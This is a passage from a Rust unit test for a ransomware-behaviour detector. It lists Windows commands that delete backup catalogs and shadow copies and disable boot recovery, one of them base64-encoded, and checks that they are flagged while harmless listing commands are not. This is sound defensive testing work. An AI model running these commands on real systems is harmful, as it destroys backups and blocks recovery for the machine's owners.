            (r"C:\Windows\System32\wbadmin.exe", "wbadmin delete catalog -quiet"),
            (r"C:\Windows\System32\wbadmin.exe", "wbadmin delete systemstatebackup -keepVersions:0"),
            (r"C:\Windows\System32\bcdedit.exe", "bcdedit /set {default} recoveryenabled No"),
            (r"C:\Windows\System32\bcdedit.exe", "bcdedit /set {default} bootstatuspolicy ignoreallfailures"),
            (r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -c \"Get-CimInstance Win32_ShadowCopy | Remove-CimInstance\""),
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                &format!("powershell -enc {}", encode("Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }")),
            ),
        ] {
            assert!(ransomware_command(Path::new(exe), cmd).is_some(), "expected detection for {cmd}");
        }
        for (exe, cmd) in [
            (r"C:\Windows\System32\vssadmin.exe", "vssadmin list shadows"),
            (r"C:\Windows\System32\wbem\WMIC.exe", "wmic shadowcopy list brief"),
            (r"C:\Windows\System32\wbadmin.exe", "wbadmin get versions"),
            (r"C:\Windows\System32\bcdedit.exe", "bcdedit /enum"),
            (r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -c \"Get-CimInstance Win32_ShadowCopy\""),
        ] {
            assert!(ransomware_command(Path::new(exe), cmd).is_none(), "false positive on {cmd}");
        }
    }
}
